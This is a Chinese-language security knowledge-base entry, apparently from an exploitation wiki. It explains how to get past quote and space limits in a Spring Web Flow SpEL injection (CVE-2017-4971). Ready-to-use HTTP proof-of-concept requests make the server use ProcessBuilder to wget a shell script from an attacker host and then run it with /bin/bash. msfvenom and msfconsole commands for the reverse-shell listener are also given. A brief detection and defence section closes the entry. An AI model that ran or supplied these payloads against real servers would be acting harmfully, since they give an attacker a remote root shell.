---
id: web-java-expression-spel-processbuilder-restricted-quote-space-wget-shell-staging
title: SpEL/ProcessBuilder 注入受双引号与空格限制时的两段式落地：先 ProcessBuilder 调 wget 把 msfvenom 的 reverse_python 脚本下到 Tomcat 进程当前目录，再 ProcessBuilder 调 /bin/bash 执行该脚本拿反弹 shell
type: scenario
domain: web
path: web/java/expression/spel
technique: spel-processbuilder-restricted-payload-wget-script-staging
tags:
- java
- spel
- processbuilder
- wget
- bash
- reverse-shell
- staging
- command-execution
cve:
- CVE-2017-4971
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1489
  verified_at: '2026-12-21T22:43:23+08:00'
  notes: 已对照原文全文与 12 张截图核对：受限条件下（msfvenom cmd/unix/reverse_python 的 python -c 双引号载荷会被闭合；原文称命令之间不能加空格并以 07 图示意未成功）先用 ProcessBuilder("wget","http://.../shell.jsp 或 shell.sh") 把文件下到 Tomcat 进程当前目录 /usr/local/tomcat（不在 webapps），先试 JSP 马放弃、改下 shell.sh 后 ProcessBuilder("/bin/bash","shell.sh") 执行拿反弹 shell（handler 为 cmd/unix/reverse_python、SHELL /bin/bash、whoami=root、容器无 ifconfig）均与原文及图 06/08-12 一致；原文无受影响版本；dedup 仅命中自身、其余候选均为不同链。未在本机复现。
url: /docs/web/java/expression/spel/web-java-expression-spel-processbuilder-restricted-quote-space-wget-shell-staging/
draft: false
kb_aliases:
- wget shell.sh 再 bash 执行
- SpEL 双引号/空格受限反弹 shell
- ProcessBuilder wget 落脚本
- msfvenom reverse_python shell 脚本落地
- wget JSP 马失败改脚本
---

## 一句话结论

当 SpEL/ProcessBuilder 注入点没法把完整反弹 shell 命令直接塞进表达式（原文：msfvenom 的 `python -c "..."` 载荷含双引号，放进请求会「被闭合」；测带空格的命令也没执行成功）时，改走两段式：表达式里先 `new java.lang.ProcessBuilder("wget","http://<attacker>/shell.sh").start()` 把 `msfvenom -p cmd/unix/reverse_python` 生成的 shell 脚本下载到 Tomcat 进程当前目录，再发 `new java.lang.ProcessBuilder("/bin/bash","shell.sh").start()` 执行——引号和空格都在下载下来的文件里，不再受表达式限制，反弹 shell 随即回连。

## 原理

- **为什么不能一步到位**：目标默认没有 python（原文先 `apt-get install python` 装上）；msfvenom 的 `cmd/unix/reverse_python` 输出形如 `python -c "exec('...base64...'.decode('base64'))"`，双引号放进 SpEL 的 `ProcessBuilder("...")` 字符串会把引号闭合掉、表达式解析失败；原文还测了带空格的命令写法，也没有执行成功（07.png；按 ProcessBuilder 语义，命令须按数组分参，含空格的整体命令会被当成单个可执行文件名）。
- **为什么 wget 能过**：`ProcessBuilder("wget","http://<attacker>/shell.sh")` 两个参数都不含双引号/内部空格，表达式干净；`wget` 默认把文件下载到**当前工作目录**——即 Tomcat 进程的 CWD（原文为 `/usr/local/tomcat`，不在 web 根目录）。
- **为什么不直接 wget JSP 马**：原文先试过 `wget` 一个 JSP 反弹马（`java/jsp_shell_reverse_tcp`），文件落在 `/usr/local/tomcat`、不在 `webapps` 下；又不能带空格/不知道绝对路径没法 `mv` 过去，只能放弃。
- **脚本执行**：`ProcessBuilder("/bin/bash","shell.sh")`（相对路径按 CWD 找）执行下载的 shell 脚本，脚本里才是 `python -c "exec(...)"`；目标装了 python，于是拿到 `/bin/bash` 反弹 shell（原文 `whoami` 为 root，容器里没有 ifconfig）。
- **为什么这套流程绕开了「引号闭合」**：引号只存在于下载到服务器的 shell.sh 文件里，请求体（SpEL 表达式）中只有 `/bin/bash` 与 `shell.sh` 两个无冲突的字符串。

## 触发条件

- 存在能执行 `new java.lang.ProcessBuilder(String,String).start()` 的 SpEL（或类似表达式）注入点，但表达式文本受双引号/空格限制，不能直接放完整反弹命令。
- 目标主机有 `wget`（curl 同理）且能出网访问攻击者的 HTTP 服务；有 `/bin/bash`。
- 需要 python 版反弹脚本时目标要有 python（原文先装 `apt-get install python`）。
- 攻击者能起 HTTP 服务（原文 `/var/www/html` + apache）并开监听（msf `exploit/multi/handler`）。

## 利用步骤

1. 生成脚本：`msfvenom -p cmd/unix/reverse_python lhost=<攻击机IP> lport=4444 -o /var/www/html/shell.sh`，起 apache 让 `http://<攻击机IP>/shell.sh` 可下载。
2. msfconsole 设置 `exploit/multi/handler`、`payload cmd/unix/reverse_python`（LHOST/LPORT），`exploit` 进入监听。
3. 注入点请求追加：`&_(new+java.lang.ProcessBuilder("wget","http://<攻击机IP>/shell.sh")).start()=iswin` → 文件下到 Tomcat CWD（`ls` 可见 `shell.sh`）。
4. 再发：`&_(new+java.lang.ProcessBuilder("/bin/bash","shell.sh")).start()=iswin`。
5. msf 收到 `Command shell session`；`whoami` 验证（原文 root）。

## PoC

```http
POST /hotels/booking?execution=e1s2 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_eventId_confirm=%&_csrf=<token>&_(new+java.lang.ProcessBuilder("wget","http://<attacker-ip>/shell.sh")).start()=iswin
```

```http
POST /hotels/booking?execution=e1s2 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_eventId_confirm=%&_csrf=<token>&_(new+java.lang.ProcessBuilder("/bin/bash","shell.sh")).start()=iswin
```

```bash
# 攻击侧
msfvenom -p cmd/unix/reverse_python lhost=<attacker-ip> lport=4444 -o /var/www/html/shell.sh
msfconsole -q -x "use exploit/multi/handler; set payload cmd/unix/reverse_python; set lhost <attacker-ip>; set lport 4444; exploit"
```

## 变体与关联

- 注入点本体：[[web-java-expression-spel-spring-webflow-cve-2017-4971-addemptyvaluemapping-rce]]。
- 同类落地：[[web-java-rce-processbuilder-array-cmd-injection-cscript-jscript-uploaded-file]]（ProcessBuilder 数组参数 + 上传文件执行）。
- 变体：wget 下载任意 `.sh`/脚本再 `bash` 执行；下载器可换 curl；也可把脚本内容换成其他工具。
- 边界：目标无 wget、不能出网、没有 bash，或表达式里连字符串引号都不允许时，该两段式不成立。

## 检测与防御

- 检测：Web 请求参数名里带 `ProcessBuilder`/`wget`/`/bin/bash`；Tomcat 工作目录出现 `shell.sh` 等陌生文件；web 进程树里出现 `wget` 子进程；容器向外连接 4444 等端口的出站流量。
- 防御：修复 SpEL 注入点、白名单参数名；限制 web 进程出网（出站白名单）；容器以非 root 最小权限运行；监控 web 进程调用 wget/bash。
